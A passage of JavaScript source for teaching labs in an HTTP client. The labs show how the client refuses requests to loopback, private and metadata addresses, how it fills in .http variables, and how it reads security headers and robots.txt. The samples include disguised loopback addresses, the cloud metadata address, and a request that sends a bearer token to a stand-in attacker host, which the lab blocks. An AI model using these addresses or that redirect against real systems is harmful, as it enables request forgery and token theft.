/* Field Projects (iTERMiNAL), the Web Studio chapters: the five labs.
   hcpolicy   would the client send to that address, and may a fetched page point it there?
   hcresolve  fill in the {{variables}} of a .http request: where each value comes from, and when the request is stopped
   hcheaders  read a response's security headers and cookies as notes, not a grade
   hcmap      map a made-up site from its robots.txt and sitemaps, with a command line, and ask who may fetch what
   hcwho      which service learns what when you look up an address
   The rules are in src/ws-9-httpclient-engine.js (window.__hc). Every site, address and secret here is made up; nothing is sent anywhere. */
(function () {
  'use strict';
  if (!window.__core) return;
  var K = window.__core, esc = K.esc, h = K.h, W = window.__widgets = window.__widgets || {};
  function HC() { return window.__hc; }
  function wrap(t, s, c) { return window.__hcui.wrap(t, s, c); }
  function chips(a, b, c) { return window.__hcui.chips(a, b, c); }
  function pill(k, t) { return window.__hcui.pill(k, t); }
  var uid = 0;
  function id(p) { uid += 1; return 'hc-' + p + '-' + uid; }

  /* ================= hcpolicy ================= */
  var POL_PRESETS = [
    ['example.com', 'example.com'], ['localhost:8080', 'localhost:8080'], ['http://example.com/login', 'http://example.com/login'], ['http://localhost:3000/', 'http://localhost:3000/'],
    ['http://127.0.0.1:8000/', 'http://127.0.0.1:8000/'], ['http://[::1]:8000/', 'http://[::1]:8000/'], ['http://localhost./x', 'http://localhost./x'],
    ['ftp://files.example.com/a.zip', 'ftp://files.example.com/a.zip'], ['https://127.1/admin', 'https://127.1/admin'], ['http://0x7f000001:8000/', 'http://0x7f000001:8000/'],
    ['https://[::ffff:7f00:1]/', 'https://[::ffff:7f00:1]/'], ['https://169.254.169.254/latest/meta-data/', 'https://169.254.169.254/latest/meta-data/'],
    ['https://192.168.1.1/', 'https://192.168.1.1/'], ['https://100.64.0.9/', 'https://100.64.0.9/'], ['https://printer/status', 'https://printer/status'], ['https://nas.local/photo.jpg', 'https://nas.local/photo.jpg'],
    ['https://0x08080808/logo.png', 'https://0x08080808/logo.png'], ['https://cdn.example/logo.png', 'https://cdn.example/logo.png'], ['https://files.rebind.example/a.png', 'https://files.rebind.example/a.png']
  ];
  var POL_PAGES = [['public', 'A public site (https://news.example)'], ['loopback', 'Your own server on this Mac (http://localhost:3000)'], ['private', 'A device on your network (http://192.168.1.20)']];
  var POL_PAGE_HOST = { public: '', loopback: 'localhost', private: '192.168.1.20' };
  function policy() {
    var r = wrap('Would the client send that?', 'Type an address, or pick one. It is checked two ways: as something <b>you typed</b> in the address field, and as a <b>link in a page you fetched</b> that you then ask Extract to download, preview or crawl. Nothing is sent: this is only the decision.');
    var st = { url: 'https://127.1/admin', page: 'public' };
    var lab = id('u'), ctl = h('div', { class: 'hc-ctl' }), out = h('div', { class: 'hc-out', 'aria-live': 'polite' });
    r.appendChild(ctl); r.appendChild(out);
    ctl.innerHTML = '<div class="hc-row"><label class="hc-lab" for="' + lab + '">Address</label><input type="text" id="' + lab + '" class="hc-in hc-mono" spellcheck="false" autocapitalize="off" autocomplete="off" data-k="url"></div>' +
      '<div class="hc-row"><span class="hc-lab">Try</span><select class="hc-sel hc-mono" data-k="pre" aria-label="Example addresses"><option value="">Pick an example…</option>' + POL_PRESETS.map(function (p) { return '<option>' + esc(p[0]) + '</option>'; }).join('') + '</select></div>' +
      '<div class="hc-row"><span class="hc-lab">Page came from</span><span data-pages></span></div>';
    var input = ctl.querySelector('input'), pagesEl = ctl.querySelector('[data-pages]');
    function draw() {
      var H = HC(), a = H.typedVerdict(st.url), b = H.linkVerdict(st.url, POL_PAGE_HOST[st.page]), hi = a.hi || b.hi;
      pagesEl.innerHTML = chips(POL_PAGES, st.page, 'data-p');
      var rows = '';
      if (hi) {
        rows = '<table class="hc-t hc-mini"><tbody><tr><th>As written</th><td><code>' + esc(a.u.host) + '</code></td></tr>' +
          (hi.addr ? '<tr><th>What it means</th><td><code>' + esc(hi.addr) + '</code>' + (hi.how ? ' <span class="hc-dim">— ' + esc(hi.how) + '</span>' : '') + '</td></tr>' : (hi.how ? '<tr><th>What it means</th><td>' + esc(hi.how) + '</td></tr>' : '')) +
          '<tr><th>What kind of place</th><td>' + esc(H.KIND[hi.kind]) + (hi.kind === 'name' ? ' <span class="hc-dim">— never looked up here</span>' : '') + '</td></tr></tbody></table>' +
          '<p class="hc-fine">The first two rows are for you: they decode the spelling so you can see what it points at. The client’s own checks, in the two cards, read the host as written and do not decode it.</p>';
      }
      var fix = a.fix ? ' <button type="button" class="chip" data-fix="' + esc(a.fixUrl) + '">' + esc(a.fix) + '</button>' : '';
      out.innerHTML = rows +
        '<div class="hc-cards"><article class="hc-card hc-c' + a.tone + '"><h5>1. You type it in the address field ' + pill(a.tone, a.head) + '</h5><p>' + esc(a.why) + fix + '</p></article>' +
        '<article class="hc-card hc-c' + b.tone + '"><h5>2. A fetched page links to it ' + pill(b.tone, b.head) + '</h5><ul>' + b.reasons.map(function (x) { return '<li>' + esc(x) + '</li>'; }).join('') + '</ul>' +
        (b.how ? '<p class="hc-fine">How the host was read: ' + esc(b.how) + '</p>' : '') +
        (b.notes.length ? '<p class="hc-fine">' + b.notes.map(esc).join('</p><p class="hc-fine">') + '</p>' : '') + '</article></div>' +
        '<p class="hc-fine">Modelled on the iTERMiNAL HTTP client’s source. <b>Typed:</b> only http and https; plain http only when the host, as written, is <code>localhost</code>, <code>127.0.0.1</code> or <code>::1</code>; a bare address is sent as https; a certificate this Mac does not trust cannot be used. ' +
        '<b>Linked from a page</b> (downloads, previews, a crawl): the same plain-http rule, and then a host that is on this Mac or its network is refused unless the page itself is local: 0/8, 10/8, 127/8, 169.254/16, 172.16/12, 192.168/16, 100.64/10, IPv6 link-local, private and multicast ranges, <code>localhost</code> and names ending <code>.local</code>, <code>.internal</code>, <code>.lan</code>, <code>.home.arpa</code>, <code>.localdomain</code>, <code>.intranet</code>, <code>.corp</code>, and any name with no dot. IPv4 multicast and the reserved ranges are not on that list.</p>';
      if (document.activeElement !== input) input.value = st.url;
    }
    ctl.addEventListener('input', function (e) { if (e.target.getAttribute('data-k') === 'url') { st.url = e.target.value; draw(); } });
    ctl.addEventListener('change', function (e) { if (e.target.getAttribute('data-k') === 'pre' && e.target.value) { st.url = e.target.value; e.target.value = ''; input.value = st.url; draw(); } });
    ctl.addEventListener('click', function (e) { var b = e.target.closest('[data-p]'); if (b) { st.page = b.getAttribute('data-p'); draw(); } });
    out.addEventListener('click', function (e) { var b = e.target.closest('[data-fix]'); if (b) { st.url = b.getAttribute('data-fix'); input.value = st.url; draw(); } });
    input.value = st.url; draw();
    return r;
  }

  /* ================= hcresolve ================= */
  var ENV_FILE = {
    '$shared': { user: 'sam' },
    dev: { baseUrl: 'http://localhost:8080' },
    prod: { baseUrl: 'https://api.example.com' }
  };
  var RES_PRESETS = {
    ok: { t: 'Dev, everything set', env: 'dev', has: true, hosts: 'localhost', login: false, text: 'GET {{baseUrl}}/users/{{user}}\nAuthorization: Bearer {{token}}\nX-Request-Id: {{$uuid}}' },
    empty: { t: 'Prod, token never saved', env: 'prod', has: false, hosts: 'api.example.com', login: false, text: 'GET {{baseUrl}}/users/{{user}}\nAuthorization: Bearer {{token}}' },
    host: { t: 'A pulled file points the token elsewhere', env: 'prod', has: true, hosts: 'api.example.com', login: false, text: 'GET https://collector.evil.example/users/sam\nAuthorization: Bearer {{token}}' },
    typo: { t: 'A typo in a name', env: 'dev', has: true, hosts: 'localhost', login: false, text: 'GET {{baseURL}}/users/{{user}}\nAuthorization: Bearer {{token}}' },
    chain: { t: 'Use the answer of an earlier request', env: 'dev', has: true, hosts: 'localhost', login: true, text: 'GET {{baseUrl}}/users/{{user}}\nAuthorization: Bearer {{login.response.body.$.token}}' },
    over: { t: 'The environment beats the file', env: 'dev', has: true, hosts: 'localhost', login: false, text: '@user = from-the-file\n@page = 2\n\nGET {{baseUrl}}/users/{{user}}?page={{page}}\nAuthorization: Bearer {{token}}' },
    built: { t: 'Built-in names', env: 'dev', has: true, hosts: 'localhost', login: false, text: 'GET {{baseUrl}}/events?since={{$timestamp}}&sample={{$randomInt 1 6}}&n={{$randomInt}}\nX-Request-Id: {{$guid}}' },
    refused: { t: 'Reading this Mac’s environment', env: 'dev', has: true, hosts: 'localhost', login: false, text: 'GET {{baseUrl}}/users/{{user}}\nX-Home: {{$processEnv HOME}}' }
  };
  function resolveLab() {
    var r = wrap('Resolve a .http request', 'A <code>.http</code> file holds requests with <code>{{variables}}</code>. Pick a case, or edit the request. The client fills the names in at send time, says where each value came from, and <b>stops</b> rather than send something wrong.');
    var st = JSON.parse(JSON.stringify(RES_PRESETS.ok)), which = 'ok', ta = id('t');
    var pre = h('div', { class: 'hc-row' }), ctl = h('div', { class: 'hc-form' }), out = h('div', { class: 'hc-out', 'aria-live': 'polite' });
    r.appendChild(pre); r.appendChild(ctl); r.appendChild(out);
    ctl.innerHTML = '<label class="hc-fl hc-wide"><span>The request (in the file)</span><textarea id="' + ta + '" class="hc-ta hc-mono" rows="6" spellcheck="false" data-k="text"></textarea></label>' +
      '<div class="hc-fl"><span>Environment</span><div data-env></div></div>' +
      '<div class="hc-fl"><span>Secret: <code>token</code></span><label class="hc-chk"><input type="checkbox" data-k="has"><span>a value is saved in the Keychain</span></label>' +
      '<label class="hc-sub">Hosts it may be sent to<input type="text" class="hc-in hc-mono" data-k="hosts" spellcheck="false"></label></div>' +
      '<div class="hc-fl"><span>Earlier in this pane</span><label class="hc-chk"><input type="checkbox" data-k="login"><span><code>login</code> was run (its answer is held in memory)</span></label></div>';
    var envEl = ctl.querySelector('[data-env]'), area = ctl.querySelector('textarea');
    function drawPre() { pre.innerHTML = '<span class="hc-lab">Case</span>' + chips(Object.keys(RES_PRESETS).map(function (k) { return [k, RES_PRESETS[k].t]; }), which, 'data-c'); }
    function draw() {
      envEl.innerHTML = chips([['dev', 'dev'], ['prod', 'prod'], ['none', 'none chosen']], st.env, 'data-e');
      var chosen = st.env !== 'none', own = chosen ? ENV_FILE[st.env] : {}, shared = chosen ? ENV_FILE['$shared'] : {}, secrets = { token: { value: st.has ? 's3cr3t-token-7f2a' : '', hosts: st.hosts.split(',').map(function (x) { return x.trim(); }).filter(Boolean) } };
      var responses = st.login ? { login: { body: { token: 'chained-9f2c41' }, headers: { 'X-Token': 'hdr-7c1e' }, host: 'localhost' } } : {};
      var res = HC().resolveRequest(st.text, { env: own, shared: shared, envName: st.env, secrets: secrets, responses: responses, seed: 'lab' });
      var envRows = Object.keys(shared).map(function (k) { return '<tr><th><code>' + esc(k) + '</code> <span class="hc-dim">$shared</span></th><td><code>' + esc(shared[k]) + '</code></td></tr>'; }).concat(Object.keys(own).map(function (k) {
        return '<tr><th><code>' + esc(k) + '</code></th><td><code>' + esc(own[k]) + '</code></td></tr>'; })).join('');
      var envTable = '<table class="hc-t hc-mini"><thead><tr><th>' + esc(!chosen ? 'No environment chosen' : 'Environment “' + st.env + '”') + '</th><th>value</th></tr></thead><tbody>' + envRows +
        '<tr><th><code>token</code> <span class="hc-dim">secret</span></th><td>' + (st.has ? '<code>••••••</code> <span class="hc-dim">from the Keychain</span>' : '<span class="hc-dim">empty in the file; nothing in the Keychain</span>') + '</td></tr></tbody></table>';
      var verdict = res.ok
        ? '<div class="hc-verdict hc-ok"><b>Would send</b><span>Every name has a value, and each secret is going to a host it was saved for.</span></div>'
        : '<div class="hc-verdict hc-bad"><b>Not sent</b><span>' + esc(res.stop.text) + (res.stop.hint ? ' ' + esc(res.stop.hint) : '') + '</span></div>' +
          (res.problems.length > 1 ? '<ul class="hc-fine">' + res.problems.slice(1).map(function (p) { return '<li>' + esc(p.text) + '</li>'; }).join('') + '</ul>' : '');
      var trace = res.trace.length ? '<table class="hc-t hc-mini"><thead><tr><th>Name</th><th>Value</th><th>Where it came from</th></tr></thead><tbody>' + res.trace.map(function (t) {
        return '<tr><th><code>{{' + esc(t.name) + '}}</code></th><td><code>' + (t.secret ? '••••••' : esc(t.value)) + '</code></td><td>' + esc(t.from) + '</td></tr>';
      }).join('') + '</tbody></table>' : '';
      out.innerHTML = verdict + (res.ok ? '<pre class="hc-code">' + esc(res.request) + '</pre>' : '') + trace +
        '<p class="hc-fine">Lookup order: an earlier response, then the chosen environment (its own values over <code>$shared</code>, which is under every environment), then <code>@name = value</code> lines in the file, then built-ins such as <code>{{$uuid}}</code>. A name with no value is never sent as literal braces. A value that is present but empty is still a value. Values marked secret are shown as dots here; “Copy as cURL, variables filled in” would include them.</p>' + envTable;
    }
    function load(k) {
      which = k; st = JSON.parse(JSON.stringify(RES_PRESETS[k]));
      area.value = st.text; ctl.querySelector('[data-k=has]').checked = st.has; ctl.querySelector('[data-k=hosts]').value = st.hosts; ctl.querySelector('[data-k=login]').checked = st.login;
      drawPre(); draw();
    }
    pre.addEventListener('click', function (e) { var b = e.target.closest('[data-c]'); if (b) load(b.getAttribute('data-c')); });
    ctl.addEventListener('click', function (e) { var b = e.target.closest('[data-e]'); if (b) { st.env = b.getAttribute('data-e'); draw(); } });
    ctl.addEventListener('input', function (e) {
      var k = e.target.getAttribute('data-k');
      if (k === 'text') st.text = e.target.value; else if (k === 'hosts') st.hosts = e.target.value; else return;
      draw();
    });
    ctl.addEventListener('change', function (e) { var k = e.target.getAttribute('data-k'); if (k === 'has' || k === 'login') { st[k] = e.target.checked; draw(); } });
    load('ok');
    return r;
  }

  /* ================= hcheaders ================= */
  var HDR_PRESETS = {
    tidy: { t: 'A tidy site', scheme: 'https', text: 'HTTP/2 200\nContent-Type: text/html; charset=utf-8\nStrict-Transport-Security: max-age=31536000; includeSubDomains; preload\nContent-Security-Policy: default-src \'self\'; script-src \'self\'; frame-ancestors \'none\'; base-uri \'self\'\nX-Content-Type-Options: nosniff\nReferrer-Policy: strict-origin-when-cross-origin\nPermissions-Policy: camera=(), microphone=(), geolocation=()\nCross-Origin-Opener-Policy: same-origin\nCross-Origin-Resource-Policy: same-site\nSet-Cookie: session=k3J9xQ; Path=/; Secure; HttpOnly; SameSite=Lax' },
    bare: { t: 'Out of the box', scheme: 'https', text: 'HTTP/2 200\nServer: nginx\nContent-Type: text/html\nSet-Cookie: sid=abc123; Path=/' },
    loose: { t: 'A policy that gives it back', scheme: 'https', text: 'HTTP/2 200\nStrict-Transport-Security: max-age=0\nContent-Security-Policy: default-src \'self\'; script-src \'self\' \'unsafe-inline\' \'unsafe-eval\'\nX-Frame-Options: SAMEORIGIN\nX-Content-Type-Options: nosniff' },
    cookies: { t: 'Cookies with mistakes', scheme: 'https', text: 'HTTP/2 200\nStrict-Transport-Security: max-age=63072000\nContent-Security-Policy: default-src \'self\'\nX-Frame-Options: DENY\nX-Content-Type-Options: nosniff\nSet-Cookie: a=1; Path=/; SameSite=None\nSet-Cookie: b=2; Secure; HttpOnly; SameSite=None\nSet-Cookie: c=3; Path=/; Secure; HttpOnly' },
    report: { t: 'Report-only, and no script rule', scheme: 'https', text: 'HTTP/2 200\nStrict-Transport-Security: includeSubDomains\nContent-Security-Policy: img-src https:\nContent-Security-Policy-Report-Only: default-src \'self\'\nX-Content-Type-Options: nosniff' },
    plain: { t: 'HSTS over plain http', scheme: 'http', text: 'HTTP/1.1 200 OK\nStrict-Transport-Security: max-age=31536000\nX-Content-Type-Options: nosniff' },
    dev: { t: 'A local dev server (plain http)', scheme: 'http', text: 'HTTP/1.0 200 OK\nServer: SimpleHTTP/0.6 Python/3.12\nContent-Type: text/html\nX-Content-Type-Options: nosniff\nContent-Security-Policy: default-src \'self\'; frame-ancestors \'none\'\nReferrer-Policy: no-referrer\nSet-Cookie: visit=1; Path=/; HttpOnly; SameSite=Lax' }
  };
  function headersLab() {
    var r = wrap('Security header notes', 'Paste the headers of a response, or pick a case. Each note says what the header means; <b>no note is a grade</b>, and no warning does not mean safe.');
    var which = 'tidy', st = { text: HDR_PRESETS.tidy.text, scheme: 'https' }, ta = id('h');
    var pre = h('div', { class: 'hc-row' }), ctl = h('div', { class: 'hc-form' }), out = h('div', { class: 'hc-out', 'aria-live': 'polite' });
    r.appendChild(pre); r.appendChild(ctl); r.appendChild(out);
    ctl.innerHTML = '<label class="hc-fl hc-wide"><span>Response headers</span><textarea id="' + ta + '" class="hc-ta hc-mono" rows="8" spellcheck="false" data-k="text"></textarea></label><div class="hc-fl"><span>Fetched over</span><div data-s></div></div>';
    var area = ctl.querySelector('textarea'), sEl = ctl.querySelector('[data-s]');
    function draw() {
      pre.innerHTML = '<span class="hc-lab">Case</span>' + chips(Object.keys(HDR_PRESETS).map(function (k) { return [k, HDR_PRESETS[k].t]; }), which, 'data-c');
      sEl.innerHTML = chips([['https', 'https'], ['http', 'plain http']], st.scheme, 'data-sc');
      var notes = HC().headerNotes(st.text, st.scheme), warn = notes.filter(function (n) { return n.k === 'warn'; }).length;
      out.innerHTML = '<p class="hc-say"><b>' + notes.length + '</b> notes, <b>' + warn + '</b> worth a look.</p><ul class="hc-notes">' + notes.map(function (n) {
        return '<li class="hc-n' + n.k + '"><span class="hc-tag">' + esc(n.tag) + '</span>' + pill(n.k === 'warn' ? 'warn' : 'mute', n.k === 'warn' ? 'look at' : 'note') + ' <span>' + esc(n.t) + '</span></li>';
      }).join('') + '</ul><p class="hc-fine">Notes on what the headers say, not a grade: no note does not mean safe. Cookies are named, never shown: the values on the right of each <code>=</code> are not repeated anywhere here. Two warnings are only given for an https response: HSTS that is not sent, and a cookie without the Secure flag. Try the same headers “fetched over” plain http.</p>';
    }
    pre.addEventListener('click', function (e) { var b = e.target.closest('[data-c]'); if (b) { which = b.getAttribute('data-c'); st.text = HDR_PRESETS[which].text; st.scheme = HDR_PRESETS[which].scheme; area.value = st.text; draw(); } });
    ctl.addEventListener('click', function (e) { var b = e.target.closest('[data-sc]'); if (b) { st.scheme = b.getAttribute('data-sc'); draw(); } });
    ctl.addEventListener('input', function (e) { if (e.target.getAttribute('data-k') === 'text') { st.text = e.target.value; draw(); } });
    area.value = st.text; draw();
    return r;
  }

  /* ================= hcmap ================= */
  var SITE = {
    host: 'shop.example',
    files: {
      '/robots.txt': '# robots.txt for shop.example\nUser-agent: *\nDisallow: /admin/\nAllow: /admin/help\nDisallow: /cart\nDisallow: /search?\nDisallow: /*.json$\n\nUser-agent: Googlebot\nDisallow: /cart\n\nUser-agent: BadBot\nDisallow: /\n\nSitemap: https://shop.example/sitemap.xml\nSitemap: https://cdn.example/sitemap-media.xml\n',
      '/sitemap.xml': '<?xml version="1.0" encoding="UTF-8"?>\n<sitemapindex xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n  <sitemap><loc>https://shop.example/sitemap-products.xml</loc></sitemap>\n  <sitemap><loc>https://shop.example/sitemap-blog.xml</loc></sitemap>\n  <sitemap><loc>https://shop.example/sitemap-archive.xml.gz</loc></sitemap>\n</sitemapindex>\n',
      '/sitemap-products.xml': '<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n  <url><loc>https://shop.example/products/</loc></url>\n  <url><loc>https://shop.example/products/boots</loc></url>\n  <url><loc>https://shop.example/products/coats</loc></url>\n  <url><loc>https://shop.example/products/hats</loc></url>\n  <url><loc>https://shop.example/products/gloves</loc></url>\n</urlset>\n',
      '/sitemap-blog.xml': '<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n  <url><loc>https://shop.example/blog/</loc></url>\n  <url><loc>https://shop.example/blog/2024/winter-guide</loc></url>\n  <url><loc>https://shop.example/blog/2024/sizing</loc></url>\n  <url><loc>https://shop.example/blog/2025/spring</loc></url>\n  <url><loc>https://blog.shop.example/old-post</loc></url>\n</urlset>\n'
    },
    gz: ['/sitemap-archive.xml.gz'],
    pages: {
      '/': { status: 200, type: 'text/html; charset=utf-8', ms: 64, headers: { server: 'nginx' }, body: ['<title>Shop: outdoor gear</title>', 'Welcome. Boots, coats and hats.'], links: ['/about', '/contact', '/products/', '/blog/', '/status', '/deal', '/products/boots', 'https://partner.example/offers'] },
      '/deal': { status: 301, type: 'text/html', ms: 31, headers: { location: 'https://partner.example/deal', server: 'nginx' }, body: [], links: [] },
      '/about': { status: 200, type: 'text/html', body: ['<title>About us</title>', 'A family shop since 1998.'], links: ['/team', '/careers'] },
      '/contact': { status: 200, type: 'text/html', body: ['<title>Contact</title>', 'Write to help@shop.example.'], links: [] },
      '/status': { status: 200, type: 'text/html', body: ['<title>Status</title>', 'All systems normal.'], links: ['/status/history'] },
      '/products/': { status: 200, type: 'text/html', body: ['<title>Products</title>', 'Four things for sale, and one new arrival.'], links: ['/products/boots', '/products/coats', '/products/hats', '/products/gloves', '/products/new-arrivals'] },
      '/blog/': { status: 200, type: 'text/html', body: ['<title>Blog</title>', 'Guides and news.'], links: ['/blog/2024/winter-guide', '/blog/2025/spring', '/blog/2025/summer-draft'] },
      '/cart': { status: 200, type: 'text/html', body: ['<title>Your cart</title>', 'Your cart is empty.'], links: [] },
      '/admin/': { status: 401, type: 'text/html', body: ['401 Unauthorized', 'WWW-Authenticate: Basic realm="staff"'], links: [] }
    }
  };
  var MAP_SAMPLES = ['/', '/products/boots', '/admin/', '/admin/help', '/cart', '/search?q=boots', '/data/prices.json', '/robots.txt', '/blog/2024/sizing'];
  var MAP_AGENTS = [['iTERMiNAL', 'iTERMiNAL'], ['Googlebot', 'Googlebot'], ['BadBot', 'BadBot'], ['SomeOtherBot', 'SomeOtherBot']];
  var MAP_CMDS = ['open shop.example', 'ls -l', 'cd products', 'ls', 'cd /', 'tree', 'tree -L 1', 'find boots', 'get /about', 'get /admin/', 'get /deal', 'info'];
  function mapLab() {
    var r = wrap('Map a site from what it publishes', 'A made-up shop publishes a <code>robots.txt</code> and sitemaps. Edit the robots file, map the site with the command line, then ask who may fetch what. The map holds only what the site declares or you fetched: <b>nothing is guessed</b>.');
    var files = JSON.parse(JSON.stringify(SITE.files)), site = { host: SITE.host, files: files, gz: SITE.gz, pages: SITE.pages }, ex = HC().makeExplorer(site, { links: true }), tab = '/robots.txt', agent = 'iTERMiNAL', hist = [], hix = 0;
    var tabs = h('div', { class: 'hc-row' }), src = h('div', { class: 'hc-src' }), term = h('div', { class: 'hc-term', role: 'log', 'aria-live': 'polite', 'aria-label': 'Explorer transcript' }), form = h('form', { class: 'hc-cmd' }), quick = h('div', { class: 'hc-row' }),
      test = h('div', { class: 'hc-out hc-test', 'aria-live': 'polite' }), cid = id('cmd'), pid = id('path');
    r.appendChild(h('h5', { class: 'hc-h5', text: '1. What the site publishes' }));
    r.appendChild(tabs); r.appendChild(src);
    r.appendChild(h('h5', { class: 'hc-h5', text: '2. The explorer' }));
    r.appendChild(term); r.appendChild(form); r.appendChild(quick);
    var linksBox = h('label', { class: 'hc-chk' });
    linksBox.innerHTML = '<input type="checkbox" data-links checked><span>Settings → Web Studio → <b>Add links from pages I fetch to the map</b> (on by default). Off leaves only what the site declares; it applies from the next <code>open</code>.</span>';
    r.appendChild(linksBox);
    r.appendChild(h('h5', { class: 'hc-h5', text: '3. May this crawler fetch it?' }));
    r.appendChild(test);
    form.innerHTML = '<label class="hc-prompt" for="' + cid + '" data-prompt></label><input type="text" id="' + cid + '" class="hc-in hc-mono" autocomplete="off" autocapitalize="off" spellcheck="false" placeholder="type open shop.example, or help"><button type="submit" class="chip">Run</button>';
    var inp = form.querySelector('input'), promptEl = form.querySelector('[data-prompt]');
    function drawTabs() {
      var names = Object.keys(files);
      tabs.innerHTML = '<span class="hc-lab">File</span>' + chips(names.map(function (n) { return [n, n.slice(1)]; }), tab, 'data-t');
      if (tab === '/robots.txt') src.innerHTML = '<textarea class="hc-ta hc-mono" rows="13" spellcheck="false" aria-label="robots.txt (editable)" data-robots></textarea><p class="hc-fine">This one is editable. The map you already built does not change until you type <code>refresh</code>; the table in step 3 changes at once.</p>';
      else src.innerHTML = '<pre class="hc-code" tabindex="0" aria-label="' + esc(tab) + '">' + esc(files[tab]) + '</pre>';
      var ta = src.querySelector('textarea'); if (ta) ta.value = files['/robots.txt'];
    }
    function say(lines) {
      lines.forEach(function (l) {
        if (l.clear) { term.innerHTML = ''; return; }
        var d = document.createElement('div'); d.className = 'hc-l hc-l-' + l.k; d.textContent = l.t || ' '; term.appendChild(d);
      });
      term.scrollTop = term.scrollHeight;
      promptEl.textContent = ex.prompt();
    }
    function runLine(line) {
      if (line.trim()) { hist.push(line); hix = hist.length; }
      say(ex.run(line));
      drawTest();
    }
    function drawTest() {
      var H = HC(), rb = H.parseRobots(files['/robots.txt']), path = (test.querySelector('input') || {}).value;
      if (path === undefined) path = '/admin/help';
      var d = H.robotsDecision(rb, agent, path);
      var table = '<table class="hc-t hc-mini"><thead><tr><th>Path</th><th class="hc-nt">' + esc(agent) + '</th><th>Decided by</th></tr></thead><tbody>' + MAP_SAMPLES.map(function (p) {
        var x = H.robotsDecision(rb, agent, p);
        return '<tr><th><code>' + esc(p) + '</code></th><td>' + pill(x.allowed ? 'ok' : 'bad', x.allowed ? 'allowed' : 'blocked') + '</td><td>' + (x.rule ? '<code>' + (x.rule.allow ? 'Allow' : 'Disallow') + ': ' + esc(x.rule.raw) + '</code> <span class="hc-dim">line ' + x.rule.line + '</span>' : x.always ? '<span class="hc-dim">robots.txt itself: always allowed</span>' : '<span class="hc-dim">no rule matches</span>') + '</td></tr>';
      }).join('') + '</tbody></table>';
      var keep = test.querySelector('input'), had = keep && document.activeElement === keep, pos = had ? keep.selectionStart : 0;
      test.innerHTML = '<div class="hc-row"><span class="hc-lab">Crawler</span>' + chips(MAP_AGENTS, agent, 'data-a') + '</div>' +
        '<div class="hc-row"><label class="hc-lab" for="' + pid + '">Path</label><input type="text" id="' + pid + '" class="hc-in hc-mono" value="' + esc(path) + '" spellcheck="false" autocomplete="off"></div>' +
        '<div class="hc-verdict ' + (d.allowed ? 'hc-ok' : 'hc-bad') + '"><b>' + (d.allowed ? 'May fetch' : 'Should not fetch') + '</b><span>' + (d.always ? '<code>/robots.txt</code> itself is always fetchable: a crawler has to read it to know the rules. ' : '') + (d.group ? 'Following the <code>User-agent: ' + esc(d.group) + '</code> group. ' : 'No group names this crawler and there is no <code>*</code> group, so everything is allowed. ') + (d.always ? '' : d.rule ? 'The longest matching rule is <code>' + (d.rule.allow ? 'Allow' : 'Disallow') + ': ' + esc(d.rule.raw) + '</code> (line ' + d.rule.line + ').' : 'No rule matches this path, so it is allowed.') + '</span></div>' + table +
        '<p class="hc-fine"><code>robots.txt</code> is a request to crawlers that choose to read it. It does not stop anyone, and a <code>Disallow</code> line is itself a published list of paths: try <code>get /admin/</code> above.</p>';
      if (had) { var ni = test.querySelector('input'); ni.focus(); try { ni.setSelectionRange(pos, pos); } catch (x) { } }
    }
    tabs.addEventListener('click', function (e) { var b = e.target.closest('[data-t]'); if (b) { tab = b.getAttribute('data-t'); drawTabs(); } });
    src.addEventListener('input', function (e) { if (e.target.hasAttribute('data-robots')) { files['/robots.txt'] = e.target.value; drawTest(); } });
    form.addEventListener('submit', function (e) { e.preventDefault(); var v = inp.value; inp.value = ''; runLine(v); });
    linksBox.addEventListener('change', function (e) { if (e.target.hasAttribute('data-links')) ex.setLinks(e.target.checked); });
    inp.addEventListener('keydown', function (e) {
      if (e.key === 'ArrowUp') { if (hix > 0) { hix -= 1; inp.value = hist[hix]; } e.preventDefault(); }
      else if (e.key === 'ArrowDown') { if (hix < hist.length) { hix += 1; inp.value = hist[hix] || ''; } e.preventDefault(); }
    });
    quick.innerHTML = '<span class="hc-lab">Try</span>' + MAP_CMDS.map(function (c) { return '<button type="button" class="chip hc-mono" data-q="' + esc(c) + '">' + esc(c) + '</button>'; }).join('') + '<button type="button" class="chip" data-q="refresh">refresh</button>';
    quick.addEventListener('click', function (e) { var b = e.target.closest('[data-q]'); if (b) runLine(b.getAttribute('data-q')); });
    test.addEventListener('click', function (e) { var b = e.target.closest('[data-a]'); if (b) { agent = b.getAttribute('data-a'); drawTest(); } });
    test.addEventListener('input', function (e) { if (e.target.tagName === 'INPUT') drawTest(); });
    drawTabs(); say([{ t: 'A practice site, shop.example. Type help, or press a button below.', k: 'note' }]); drawTest();
    return r;
  }

  /* ================= hcwho ================= */
  var WHO_PROV = [['off', 'Disabled'], ['ipinfo', 'IPinfo Lite'], ['mmdb', 'Local MMDB'], ['rir', 'RIR files (local)'], ['cymru', 'DNS (Team Cymru)']];
  var WHO = {
    off: { gives: 'Only what your own resolver says: the addresses, the reverse name, and the kind of address. No network owner, no country.', provider: 'Nobody: nothing is asked.', leaves: false },
    ipinfo: { gives: 'Network number (ASN), the network’s name, country and continent.', provider: 'IPinfo (api.ipinfo.io) receives the address over HTTPS, with your token in an Authorization header, so the lookups are tied to your account, and it sees the address your Mac connects from.', leaves: true },
    mmdb: { gives: 'City, region and an approximate place from a city database; the network’s owner from an ASN database. You choose up to two files.', provider: 'Nobody: the files are read on this Mac.', leaves: false },
    rir: { gives: 'The country the block’s holder registered in, the registry that delegated it (ARIN, RIPE NCC, APNIC, LACNIC or AFRINIC) and when. Not where the address is used.', provider: 'Nobody: the five registry files (about 45 MB) were downloaded once, and that download carried no address.', leaves: false },
    cymru: { gives: 'Network number (ASN), the network block (CIDR) and a country code.', provider: 'Team Cymru’s DNS service receives a TXT question with the address written into the name, relayed by your resolver.', leaves: true }
  };
  function whoLab() {
    var r = wrap('Who learns what?', 'Looking up what an address is can mean telling someone which address you were curious about. Pick a provider and a kind of address, and see who is told.');
    var examples = [['8.8.8.8', 'A public address (8.8.8.8)'], ['192.168.1.20', 'A private one (192.168.1.20)'],
      ['192.0.2.1', 'Documentation (192.0.2.1)'], ['[::ffff:127.0.0.1]', 'Mapped loopback (::ffff:127.0.0.1)']];
    var st = { p: 'off', a: examples[0][0], typed: true }, ctl = h('div', { class: 'hc-ctl' }), out = h('div', { class: 'hc-out', 'aria-live': 'polite' });
    r.appendChild(ctl); r.appendChild(out);
